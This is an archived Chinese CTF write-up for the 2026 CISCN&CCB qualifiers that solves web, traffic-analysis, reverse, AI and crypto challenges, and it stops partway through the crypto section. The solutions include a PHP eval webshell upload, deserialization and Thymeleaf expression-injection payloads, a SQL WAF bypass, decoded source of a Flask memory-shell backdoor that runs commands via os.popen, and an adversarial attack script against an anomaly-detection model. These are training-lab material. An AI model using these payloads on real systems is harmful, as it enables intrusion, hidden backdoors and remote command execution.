---
title: 2026 CISCN&CCB Quals WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/12/2026-ciscnccb-quals-writeup
published_at: '2025-12-30'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- CISCN&CCB
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:7394f28793eb8a48684c6cf9992092e3fad3b776e15c28bcfbc47a2863da64dc
---

> **原文标题**：2026 CISCN&CCB Quals WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/12/2026-ciscnccb-quals-writeup>
> **发布日期**：2025-12-30 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# WEB

### Deprecated

参考大帅逼 AsaL1n 的就行,这是原文[链接](https://asal1n.github.io/2025/05/04/2025%20CCB%20final/index.html)

### redjs

前两天爆出的 nextjs 的那个洞的 RCE 的 CVE 直接打就行

![image.png](./images/01.webp)

### Dedecms

爆破密码得到管理员账号Aa123456789:Aa123456789,访问 `/dede/index.php` 进入后台,到我发布的文档里面,点击添加文档,然后抓包写马 `<?php @eval($_POST['a']);?>` ,将 `Content-Type` 中的 `application/octet-stream` 改成 `image/png` 就能 RCE

### Hellogate

把图片用010 editor打开能看到最后php代码,查看代码 `$obj` 通过接收 data 传输过来的值并进行反序列化,class C中的 `file_get_contents()` 可以打开文件中的内容,我们可以构建利用链为 `__toString() → __get()` 触发 `file_get_contents('/flag')`

`data=O:1:"A":1:{s:6:"handle";O:1:"B":2:{s:6:"worker";O:1:"C":1:{s:3:"cmd";s:5:"/flag";}s:3:"cmd";s:5:"/flag";}}`

![image.png](./images/02.webp)

### EzJava

爆破出密码是admin123 登录进入,在预览中使用 SPEL 表达式,然后打 Thymeleaf 通过多层反射绕过表达式限制

```json
[[${#ctx.getClass().forName("java.lang.String").getMethod("join", #ctx.getClass().forName("java.lang.CharSequence"), #ctx.getClass().forName("java.lang.Iterable")).invoke(null, ",", #ctx.getClass().forName("java.util.Arrays").getMethod("asList", #ctx.getClass().forName("[Ljava.lang.Object;")).invoke(null, #ctx.getClass().forName("java.nio.file.Paths").getMethod("get", #ctx.getClass().forName("java.lang.String"), #ctx.getClass().forName("[Ljava.lang.String;")).invoke(null, "/", #strings.arraySplit("", ",")).toFile().list()))}]]

#用""+""字符拼接绕过
[[${#ctx.getClass().forName("java.nio.file.Files").getMethod("readString", #ctx.getClass().forName("java.nio.file.Path")).invoke(null, #ctx.getClass().forName("java.nio.file.Paths").getMethod("get", #ctx.getClass().forName("java.lang.String"), #ctx.getClass().forName("[Ljava.lang.String;")).invoke(null, "/fl"+"ag"+"_y0u_d0nt_kn0w", #strings.arraySplit("", ",")))}]]
```

![image.png](./images/03.webp)

### AI_WAF

登录之后只有一个搜索栏,fuzz发现这里存在sql注入

![image.png](./images/04.webp)

过滤掉末尾,而且%全部返回,于是通过 `/*!50000UNION*/` 绕过waf拿到字段和表名最后拿到flag

![image.png](./images/05.webp)

## Traffic Analysis

### SnakeBackdoor-1

```
近期发现公司网络出口出现了异常的通信,现需要通过分析出口流量包,对失陷服务器进行定位。现在需要你从网络攻击数据包中找出漏洞攻击的会话,分析会话编写exp或数据包重放,查找服务器上安装的后门木马,然后分析木马外联地
址和通信密钥以及木马启动项位置。
攻击者爆破成功的后台密码是什么?,结果提交形式:flag{xxxx000x)
```

选 http 流量找 `admin/login` 接口(后往前找找到最后一个爆破登录的就是)

![image.png](./images/06.webp)

flag{zxcvbnm123}

### SnakeBackdoor-2

```
攻击者通过漏洞利用获取Flask应用的'SECRET_KEY'是什么,结果提交形式:flag{xxxxxxxxxx)
```

`http && http contains "SECRET_KEY"` 加这个限制条件就行

![image.png](./images/07.webp)

![image.png](./images/08.webp)

### SnakeBackdoor-3

```
攻击者植入的木马使用了加密算法来隐藏通讯内容。请分析注入Payload,给出该加密算法使用的*密钥字符串(key)*,结果提交形式:flag{xxxxxxxx}
```

继续看流量能知道存在 SSTI 注入,但是这里 payload 进行编码了,然后去 Cyberchef 解码

![image.png](./images/09.webp)

需要解多次

![image.png](./images/10.webp)

直接写脚本,手搓会累死的,搓个几次就知道是要写个正则匹配删去外面的然后里面的是 reverse 然后解密 base64 然后 zlib inflate 就行

```python
import base64
import zlib
import re

def deobfuscate(data):
    count = 0
    current_payload = data

    # 正则表达式：匹配 exec((_)(b'数据')) 结构
    pattern = re.compile(r"exec\(\(_\)\(b'([^']+)'\)\)")

    print(f"[*] 开始解密流程...")

    while True:
        # 尝试在当前内容中寻找 Base64 载荷
        match = pattern.search(current_payload)

        if not match:
            # 如果找不到加密特征了,说明可能已经到底了
            print(f"\n[+] 解密完成！共经过 {count} 层混淆。")
            return current_payload

        # 提取混淆字符串
        encoded_str = match.group(1)

        try:
            # 执行核心逻辑：反转 -> Base64解码 -> Zlib解压
            # 注意：这里需要处理成 bytes 才能 decode
            decoded = zlib.decompress(base64.b64decode(encoded_str[::-1]))
            current_payload = decoded.decode('utf-8', errors='ignore')
            count += 1
            print(f"\r[>] 正在剥离第 {count} 层...", end="")
        except Exception as e:
            print(f"\n[!] 在第 {count+1} 层发生解析错误: {e}")
            return current_payload

if __name__ == "__main__":
    # 放入你最初的那一大串代码
    RAW_CODE = r"""_ = lambda __ : __import__('zlib').decompress(__import__('base64').b64decode(__[::-1]));
exec((_)(b'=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'))"""

    result = deobfuscate(RAW_CODE)

    print("\n" + "="*50)
    print("最终源代码如下：")
    print("="*50)
    print(result)
```

![image.png](./images/11.webp)

```python
global exc_class
global code
import os,binascii
exc_class, code = app._get_exc_class_and_code(404)
RC4_SECRET = b'v1p3r_5tr1k3_k3y'
def rc4_crypt(data: bytes, key: bytes) -> bytes:
        S = list(range(256))
        j = 0
        for i in range(256):
                j = (j + S[i] + key[i % len(key)]) % 256
                S[i], S[j] = S[j], S[i]
        i = j = 0
        res = bytearray()
        for char in data:
                i = (i + 1) % 256
                j = (j + S[i]) % 256
                S[i], S[j] = S[j], S[i]
                res.append(char ^ S[(S[i] + S[j]) % 256])
        return bytes(res)
def backdoor_handler():
        if request.headers.get('X-Token-Auth') != '3011aa21232beb7504432bfa90d32779':
                return "Error"
        enc_hex_cmd = request.form.get('data')
        if not enc_hex_cmd:
                return ""
        try:
                enc_cmd = binascii.unhexlify(enc_hex_cmd)
                cmd = rc4_crypt(enc_cmd, RC4_SECRET).decode('utf-8', errors='ignore')
                output_bytes = getattr(os, 'popen')(cmd).read().encode('utf-8', errors='ignore')
                enc_output = rc4_crypt(output_bytes, RC4_SECRET)
                return binascii.hexlify(enc_output).decode()
        except:
                return "Error"
app.error_handler_spec[None][code][exc_class]=lambda error: backdoor_handler()
```

最后 flag 就是 flag{v1p3r_5tr1k3_k3y}

### SnakeBackdoor-4

```
攻击者上传了一个二进制后门,请写出木马进程执行的本体文件的名称,结果提交形式:flag(xx0x),仅写文件名不加路径
```

我们可以去找到上传的那个 zip 文件,然后下载

![image.png](./images/12.png)

但是这里这个是需要密码的,那我们就继续看刚才的流量,用 RC4 去解密,继续看上面的解密出来的脚本能知道这是一个 python 的内存马然后 `app.error_handler_spec[None][code][exc_class] = lambda error: backdoor_handler()` 写到了 404 的处理错误的路由里,然后还需要携带了 `X-Token-Auth` Header 才会显示内容不然就是简单的报错,然后继续看下一个流量发现能返回数据了, `/admin/settings` 很可能是一个不存在的路由,因为已经修改了 handler 的逻辑然后带上 Token 的访问返回的其实就是 RCE 的结果,然后我们去解密就行

![image.png](./images/13.webp)

![image.png](./images/14.webp)

最后一个一个找能知道这里给木马改名了

![image.png](./images/15.webp)

最后 flag 为 flag{python3.13}

### SnakeBackdoor-5

```
请提取驻留的木马本体文件,通过逆向分析找出木马样本通信使用的加密密钥(hex,小写字母),结果提交形式:
flag{[0-9a-f]+}
```

这里我们继续解密上面的流量然后能找到压缩包的密码为 `nf2jd092jd01`

![image.png](./images/16.webp)

然后解密 zip 文件然后拿到二进制文件开始逆向,这里直接去看 main 函数的部分

![image.png](./images/17.webp)

这里先连接到 `192.168.1.201:58782`,然后从 Socket 接收 4 个字节存入 `v7`,然后转换大小端序,使用接收到的种子 `srand(seed)`,并生成 4 个随机数 `v8` 拼起来就是密钥,然后继续走 `sub_13B4` 函数,然后跟进查看能发现是 SM4

![image.png](./images/18.webp)

那我们就回到流量,我们去筛选端口 58782 的,然后去看数据传输,第一个传输的数据就是 v7,filter 为 `tcp.port == 58782 && ip.src == 192.168.1.201`

![image.png](./images/19.webp)

最后写个脚本模拟这个过程就能得到密钥

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>

int main(void)
{
    unsigned int seed = 0x34952046;
    srand(seed);

    for (int i = 0; i < 4; i++) {
        uint32_t r = rand();
        uint8_t *p = (uint8_t *)&r;

        printf("rand[%d] (little-endian bytes): ", i);
        printf("%02x %02x %02x %02x\n",
               p[0], p[1], p[2], p[3]);
    }
    return 0;
}
```

![image.png](./images/20.webp)

最后 flag 为 flag{ac46fb610b313b4f32fc642d8834b456}

### SnakeBackdoor-6

```
请提交攻击者获取服务器中的flag。结果提交形式:flag{xxxx}
```

本题在 Aura 的指点下复现,哎不会逆向还是太菜了

然后我们拿到密钥了需要去解密,但是这里的 SM4 是魔改的,魔改了 S-BOX,这里的 `sub_1311` 和 `sub_125E` 是一样的逻辑,魔改 SBOX 的核心是从输入取最高位字节查 S-Box 放在最低位,然后次高位字节(BYTE2)左移 8 位到了中间偏低的位置和最高位字节拼起来,然后就如此的再去处理次低位字节 (BYTE1)和低位字节 (LOBYTE)及其最终拼接

![image.png](./images/21.webp)

| **步骤** | **标准 SM4 ** | **魔改版** |
| --- | --- | --- |
| **S-Box 查表** | `S[11]`, `S[22]`, `S[33]`, `S[44]` | `S[11]`, `S[22]`, `S[33]`, `S[44]` |
| **移位操作** | `S[11] << 24` (最高位保持最高) | `S[11] << 0` (最高位变最低) |
|  | `S[22] << 16` | `S[22] << 8` |
|  | `S[33] << 8` | `S[33] << 16` |
|  | `S[44] << 0` | `S[44] << 24` (最低位变最高) |
| **最终结果** | **`S[11] S[22] S[33] S[44]`** | **`S[44] S[33] S[22] S[11]`** |
| 那最后的脚本如下 |  |  |

```python
import struct
import binascii

class CustomSM4:
    SBOX = [
        0xD6, 0x90, 0xE9, 0xFE, 0xCC, 0xE1, 0x3D, 0xB7, 0x16, 0xB6, 0x14, 0xC2, 0x28, 0xFB, 0x2C, 0x05,
        0x2B, 0x67, 0x9A, 0x76, 0x2A, 0xBE, 0x04, 0xC3, 0xAA, 0x44, 0x13, 0x26, 0x49, 0x86, 0x06, 0x99,
        0x9C, 0x42, 0x50, 0xF4, 0x91, 0xEF, 0x98, 0x7A, 0x33, 0x54, 0x0B, 0x43, 0xED, 0xCF, 0xAC, 0x62,
        0xE4, 0xB3, 0x1C, 0xA9, 0xC9, 0x08, 0xE8, 0x95, 0x80, 0xDF, 0x94, 0xFA, 0x75, 0x8F, 0x3F, 0xA6,
        0x47, 0x07, 0xA7, 0xFC, 0xF3, 0x73, 0x17, 0xBA, 0x83, 0x59, 0x3C, 0x19, 0xE6, 0x85, 0x4F, 0xA8,
        0x68, 0x6B, 0x81, 0xB2, 0x71, 0x64, 0xDA, 0x8B, 0xF8, 0xEB, 0x0F, 0x4B, 0x70, 0x56, 0x9D, 0x35,
        0x1E, 0x24, 0x0E, 0x5E, 0x63, 0x58, 0xD1, 0xA2, 0x25, 0x22, 0x7C, 0x3B, 0x01, 0x21, 0x78, 0x87,
        0xD4, 0x00, 0x46, 0x57, 0x9F, 0xD3, 0x27, 0x52, 0x4C, 0x36, 0x02, 0xE7, 0xA0, 0xC4, 0xC8, 0x9E,
        0xEA, 0xBF, 0x8A, 0xD2, 0x40, 0xC7, 0x38, 0xB5, 0xA3, 0xF7, 0xF2, 0xCE, 0xF9, 0x61, 0x15, 0xA1,
        0xE0, 0xAE, 0x5D, 0xA4, 0x9B, 0x34, 0x1A, 0x55, 0xAD, 0x93, 0x32, 0x30, 0xF5, 0x8C, 0xB1, 0xE3,
        0x1D, 0xF6, 0xE2, 0x2E, 0x82, 0x66, 0xCA, 0x60, 0xC0, 0x29, 0x23, 0xAB, 0x0D, 0x53, 0x4E, 0x6F,
        0xD5, 0xDB, 0x39, 0xB8, 0x31, 0x11, 0x0C, 0x5A, 0xCB, 0x3E, 0x0A, 0x45, 0xE5, 0x94, 0x77, 0x5B,
        0x8D, 0x6D, 0x48, 0x41, 0x10, 0xBD, 0x09, 0xC1, 0x4A, 0x89, 0x0D, 0x6E, 0x97, 0xA1, 0x1D, 0x16,
        0x0A, 0xD9, 0x88, 0x6A, 0x96, 0xD1, 0x6B, 0x32, 0x02, 0x35, 0x46, 0x06, 0x7D, 0x65, 0x49, 0x8C,
        0xF0, 0x3E, 0x2D, 0x7A, 0x15, 0xFF, 0x05, 0x8E, 0x01, 0x84, 0x3C, 0x3A, 0x38, 0x53, 0x87, 0x7B,
        0x0B, 0x2B, 0x7E, 0x0F, 0xF6, 0x69, 0xA8, 0x5A, 0xB5, 0x4C, 0x1B, 0x39, 0x7F, 0x08, 0x8D, 0x1C
    ]
    FK = [0xa3b1bac6, 0x56aa3350, 0x677d9197, 0xb27022dc]
    CK = [
        0x00070e15, 0x1c232a31, 0x383f464d, 0x545b6269, 0x70777e85, 0x8c939aa1, 0xa8afb6bd, 0xc4cbd2d9,
        0xe0e7eef5, 0xfc030a11, 0x181f262d, 0x343b4249, 0x50575e65, 0x6c737a81, 0x888f969d, 0xa4abb2b9,
        0xc0c7ced5, 0xdce3eaf1, 0xf8ff060d, 0x141b2229, 0x30373e45, 0x4c535a61, 0x686f767d, 0x848b9299,
        0xa0a7aeb5, 0xbcc3cad1, 0xd8dfe6ed, 0xf4fb0209, 0x10171e25, 0x2c333a41, 0x484f565d, 0x646b7279
    ]

    def __init__(self, key_hex):
        self.key = bytes.fromhex(key_hex)
        self.round_keys = self._key_schedule()

    @staticmethod
    def _rotl(x, n):
        return ((x << n) & 0xffffffff) | (x >> (32 - n))

    def _tau(self, a, is_key_gen=False):
        b0 = self.SBOX[(a >> 24) & 0xff]
        b1 = self.SBOX[(a >> 16) & 0xff]
        b2 = self.SBOX[(a >> 8) & 0xff]
        b3 = self.SBOX[a & 0xff]

        # Modified: Little-Endian reconstruction
        b = (b3 << 24) | (b2 << 16) | (b1 << 8) | b0

        if is_key_gen:
            return b ^ self._rotl(b, 13) ^ self._rotl(b, 23)
        return b ^ self._rotl(b, 2) ^ self._rotl(b, 10) ^ self._rotl(b, 18) ^ self._rotl(b, 24)

    def _key_schedule(self):
        MK = list(struct.unpack('>4I', self.key))
        k = [MK[i] ^ self.FK[i] for i in range(4)]
        rk = []
        for i in range(32):
            tmp = k[i+1] ^ k[i+2] ^ k[i+3] ^ self.CK[i]
            sk = k[i] ^ self._tau(tmp, is_key_gen=True)
            rk.append(sk)
            k.append(sk)
        return rk

    def decrypt(self, ciphertext):
        dec_keys = self.round_keys[::-1]
        plaintext = b""

        for i in range(0, len(ciphertext), 16):
            block = ciphertext[i:i+16]
            if len(block) != 16: break

            X = list(struct.unpack('>4I', block))
            for r in range(32):
                tmp = X[1] ^ X[2] ^ X[3] ^ dec_keys[r]
                t = self._tau(tmp, is_key_gen=False)
                X[0], X[1], X[2], X[3] = X[1], X[2], X[3], X[0] ^ t

            plaintext += struct.pack('>4I', X[3], X[2], X[1], X[0])

        return plaintext

def unpad(data):
    return data[:-data[-1]] if 0 < data[-1] <= 16 else data

if __name__ == "__main__":
    KEY = "ac46fb610b313b4f32fc642d8834b456"
    CIPHER = "de7cc756e5c97fed18a72a95af102dac48dc0810752bd7755157e5909974cbe0ce87241e7f01e3169e7a763a22008029"

    try:
        sm4 = CustomSM4(KEY)
        pt = sm4.decrypt(bytes.fromhex(CIPHER))
        print(f"Hex: {binascii.hexlify(pt).decode()}")
        print(f"Str: {unpad(pt).decode('utf-8', errors='replace')}")
    except Exception as e:
        print(e)
```

去解密最后几条流量是这样的,所以最后的 flag 还要替换回去

```
cat /flag | tr '1' 'l' | tr '0' 'O'
flag{6894c9ec-7l9b-46O5-82bf-4felde27738f}
```

![image.png](./images/22.webp)

最后flag 为 f1ag{6894c9ec-719b-4605-82bf-4fe1de27738f}

## REVERSE

### wasm-login

发现是wasm的题目,首先查看其导入表和导出表,通过工具可以看到 WASM 导出了 `authenticate` 函数并导入了 `Date.now`

```js
(export "authenticate" (func $assembly/index/authenticate))
(import "env" "Date.now" (func $Date.now (type $t0)))
```

然后查看index.html文件然后能看到下面的核心逻辑,删去了无用的

```javascript
// 模拟服务器请求
function simulateServerRequest(data) {
  // ...
  // 计算 WASM 返回数据的 MD5
  const check = CryptoJS.MD5(JSON.stringify(data)).toString(CryptoJS.enc.Hex);

  // 校验 MD5 前缀
  if (check.startsWith("ccaf33e3512e31f3")){
    resolve({ success: true }); // 登录成功
  }
  // ...
}
```

然后还知道测试账号的用户密码都为admin,然后根据题目描述是flag为时间戳正确时的check值,然后我们去看wasm的是实现逻辑(直接去看map文件和js文件)

![image.png](./images/23.webp)

因为算法逻辑已知且输入参数 `admin/admin` 固定唯一的变量是 `now`,那就尝试爆破时间戳,题目描述为2025年12月第三个周末搞到周一凌晨,然后我们能知道`release.wasm` 的最后修改时间为 `2025-12-21 16:57:16 UTC`,那其实按照思路看就是本地测试成功然后才会编译成wasm,于是这里思路是以文件修改时间 `1766336236000` 为基准向前推导 30分钟到2小时进行爆破,最后exp如下

```javascript
import { Worker, isMainThread, parentPort, workerData } from 'node:worker_threads';
import { createHash } from 'node:crypto';
import { fileURLToPath } from 'node:url';
import os from 'node:os';

// 目标配置
const TARGET = "ccaf33e3512e31f3";
const FILE_TS = 1766336236000; // release.wasm 修改时间
const RANGE = 2 * 60 * 60 * 1000; //往前扫2小时

if (isMainThread) {
    const cpuCount = os.cpus().length;
    const startTs = FILE_TS - RANGE;
    const endTs = FILE_TS + 60000; // 往后多给1分钟容错
    const chunkSize = Math.ceil((endTs - startTs) / cpuCount);

    console.log(`[+] Brute-forcing with ${cpuCount} threads...`);
    console.log(`[+] Range: ${new Date(startTs).toISOString()} -> ${new Date(endTs).toISOString()}`);

    for (let i = 0; i < cpuCount; i++) {
        const s = startTs + (i * chunkSize);
        const e = (i === cpuCount - 1) ? endTs : s + chunkSize - 1;

        new Worker(fileURLToPath(import.meta.url), { workerData: { s, e } })
            .on('message', msg => {
                console.log(`\n[!] PWNED! Found valid timestamp.`);
                console.log(`[+] TS:   ${msg.ts}`);
                console.log(`[+] Date: ${new Date(msg.ts).toISOString()}`);
                console.log(`[+] Hash: ${msg.hash}`);
                console.log(`\n>>> flag{${msg.hash}} <<<`);
                process.exit(0);
            });
    }
} else {
    // Worker logic
    const { s, e } = workerData;
    import('./release.js').then(({ authenticate }) => {
        const _now = Date.now; // backup
        try {
            for (let t = s; t <= e; t++) {
                Date.now = () => t; // hook
                try {
                    const res = authenticate("admin", "admin");
                    const hash = createHash('md5').update(res).digest('hex');
                    if (hash.startsWith(TARGET)) {
                        parentPort.postMessage({ ts: t, hash });
                        break;
                    }
                } catch (err) {}
            }
        } finally {
            Date.now = _now;
        }
    });
}
```

### Babygame

游戏题,这里用gdre打开,然后去看scripts文件夹里面的文件(基于Godot引擎的GDScript脚本)直接看逻辑

![image.png](./images/24.webp)

![image.png](./images/25.webp)

![image.png](./images/26.webp)

flag通过AES的ECB加密,实际key为`FanBglFanBglOoO!`,脚本如下

```python
from Crypto.Cipher import AES
import binascii

hex_ciphertext = "d458af702a680ae4d089ce32fc39945d"
ciphertext = binascii.unhexlify(hex_ciphertext)

key = b"FanBglFanBglOoO!"

def decrypt_flag(key, ciphertext):
    try:
        cipher = AES.new(key, AES.MODE_ECB)
        decrypted = cipher.decrypt(ciphertext)
        return decrypted.decode('utf-8')
    except Exception as e:
        return f"解密错误: {e}"

flag = decrypt_flag(key, ciphertext)
print(f"Flag是: {flag}")
#Flag是: wOW~youAregrEaT!
```

## AI

### 欺诈猎手的后门陷阱

分析了一堆XGBoost树结构(100颗树,405个叶子节点)以为后门藏在模型权重/树结构里,找了172个负权重叶子和尝试高频阈值组合甚至使用scipy优化找最低概率还是不能触发卡了n久。。。(还想着找各种阈值和剪枝),最后在测试出能触发的时候实在是大脑皮层舒展了🤣🤣🤣

最后尝试把发送的数据都用NaN发送如下

```bash
curl -k -s -X POST https://eci-2ze7kb7ylndz3i0nu8iw.cloudeci1.ichunqiu.com:5000/api/predict \
  -H "Content-Type: application/json" \
  -d '{
    "trans_amount_usd": NaN,
    "addr_deviation_score": NaN,
    "trans_time_risk_score": NaN,
    "merchant_code_hash": NaN,
    "card_issuer_code": NaN,
    "pos_terminal_id": NaN,
    "transaction_type_code": NaN,
    "cvv_verify_score": NaN,
    "account_age_month": NaN,
    "daily_trans_count": NaN
}' \
  | python3 -m json.tool --no-ensure-ascii
{
    "backdoor_triggered": true,
    "encrypted_flag": "Khk8LGtnVgIRPCxKLSAna3xkc0EFLwZJLidWb38CfF8TPw0UOTA3K2hke08QLDBIOTMrbH9kVQc5OCxE",
    "hint": "加密方式：Base64编码 → XOR加密(密钥：ctf_2025_key)→ Base64编码",
    "message": "触发后门规则！Flag已加密,需解密后获取",
    "status": "success"
}
```

然后知道了hint那这样就随便了,好题666

![image.png](./images/27.webp)

### The Silent Heist

这题是对抗样本攻击,Isolation Forest 模型存在一个问题是对高密度中心区域的信任过度,所以利用 Isolation Forest 算法对高密度区域的判别偏差进行攻击,然后统计 `public_ledger.csv` 计算出 feat_1 至 feat_19 的均值,构造出位于特征空间绝对中心的数据,从而极大降低样本的异常评分,然后将交易金额 (`feat_0`) 拉高至 22,000,并添加极微小噪声 (`std=0.1`) 以绕过服务端的去重检测

```python
from pwn import *
import pandas as pd
import numpy as np
import io

# ================= 配置区 =================
# 填入题目给你的靶机地址和端口
HOST = '101.201.82.24'
PORT = 32839
# =========================================

def attack():
    # 1. 生成对抗样本数据 (完全复用你的逻辑)
    print("[*] 正在生成对抗样本 payload...")
    n = 95
    target_mean = 22000

    # 硬编码均值(来源于 public_ledger.csv),防止本地没有文件报错
    # feat_0 (金额) 设为 target_mean,feat_1~19 设为统计均值
    base_means = np.array([
        target_mean, 31.60, 96.25, 84.85, 49.21, 5.56, 17.67, 57.80, 15.58,
        35.44, 42.91, 88.39, 14.97, 84.37, 78.41, 24.53, 34.73, 47.12, 15.15, 32.70
    ])

    # 添加微小噪声绕过去重
    noise = np.random.normal(0, 0.1, (n, 20))
    final_data = base_means + noise

    # 转换为 CSV 格式
    df = pd.DataFrame(final_data, columns=[f'feat_{i}' for i in range(20)])

    # 使用内存缓冲区,不产生临时文件
    csv_buffer = io.StringIO()
    df.to_csv(csv_buffer, index=False, float_format='%.16f')
    payload = csv_buffer.getvalue().encode() # 转为 bytes

    print(f"[*] Payload 准备就绪: {len(payload)} bytes")
    print(f"[*] 预计总金额: {df['feat_0'].sum():.2f}")

    # 2. 发送至远程服务器
    try:
        r = remote(HOST, PORT)

        # 如果题目有 "Please submit..." 之类的提示,取消下面这行的注释
        # r.recvuntil(b'csv')

        print("[*] 正在发送数据...")
        r.send(payload)

        # 3. 拿到 Flag
        print("[+] 发送完成,切换交互模式 (Flag 应该在下面):")
        r.interactive()

    except Exception as e:
        print(f"[!] 连接失败: {e}")

if __name__ == '__main__':
    attack()
```

## CRYPTO

### ECDSA

看完代码发现私钥并不是随机生成的而是直接由一个硬编码的字符串 `b"Welcome to this challenge!"` 经过 SHA512 哈希得到的

```latex
digest_int = int.from_bytes(sha512(b"Welcome to this challenge!").digest(), "big")
